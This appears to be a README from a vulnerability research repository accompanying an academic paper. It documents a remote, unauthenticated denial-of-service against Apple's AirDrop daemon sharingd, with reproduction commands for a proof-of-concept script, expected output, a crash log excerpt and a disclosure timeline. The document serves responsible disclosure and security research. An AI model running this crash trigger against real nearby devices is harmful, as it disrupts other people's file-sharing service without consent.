# V1 — AirDrop Fatal Assertion DoS


> **Paper**: *Protocol Prying: Systematic Vulnerability Research in the Apple AirDrop and Android Quick Share Proximity Transfer Protocols*  
> **Venue**: WOOT'26 (20th USENIX WOOT Conference on Offensive Technologies)  
> **Authors**: Arash Ale Ebrahim, Nils Ole Tippenhauer

---

**CVE**: Pending  
**CWE**: CWE-617 (Reachable Assertion)  
**CVSS**: 6.5 (AV:A/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H)  
**Paper section**: §4.1

---

## Vulnerability Description

Swift's `fatalError()` is unconditionally fatal (unlike `assertionFailure`, which is compiled out in release builds). In `sharingd`, a `fatalError` is reachable from an HTTP request to an unhandled path. Any device within AWDL range (~10–30 m) can trigger it without authentication, crashing the daemon.

**Root cause**: `sharingd`'s HTTP dispatch table does not have a catch-all error return for unrecognized paths. Instead, unhandled paths reach a Swift `fatalError("unimplemented")` branch.

**Impact**: Remote crash of `sharingd` (denial of service). AirDrop becomes unavailable until the daemon restarts (~2–5 seconds). No code execution.

---

## Files

| File | Description |
|------|-------------|
| `poc_sharingd_unhandled_path.py` | PoC reproducer |
| `APPLE-DISCLOSURE-REPORT.md` | Full disclosure sent to Apple Product Security |
| `ROOT-CAUSE-ANALYSIS.md` | Root cause analysis with disassembly |
| `crash-logs/` | 5 crash logs (macOS 15.7.4 × 4, macOS 26.3 × 1) |

---

## Reproduction

**Requirements**: Python 3.10+, `scapy`, a Mac target with AirDrop enabled.

```bash
# Remote target over AWDL:
python3 poc_sharingd_unhandled_path.py --target fe80::TARGET_ADDR%awdl0

# Local test (crashes this machine's sharingd):
python3 poc_sharingd_unhandled_path.py --local
```

**Expected output**:
```
[*] Connecting to fe80::TARGET_ADDR%awdl0:8770 over TLS...
[*] Sending malformed request to unhandled path...
[+] Connection closed by peer — crash likely triggered
[+] Confirm: sharingd PID changed (was 12345, now 13456)
```

---

## Crash Log Evidence

`crash-logs/sharingd-2026-02-18-155815.ips` — Representative crash log.

Key fields:
```
Exception Type:  EXC_BAD_INSTRUCTION (SIGTRAP)
Triggered by Thread: 0

Thread 0 Crashed:
  0  libswiftCore.dylib   swift_fatalError + 0x24
  1  sharingd             ??? (AirDrop HTTP dispatch path)
```

---

## Disclosure Timeline

- **2026-02-20**: Reported to Apple Product Security  
- **2026-02-22**: Apple acknowledged receipt  
- **Status**: Patch in progress
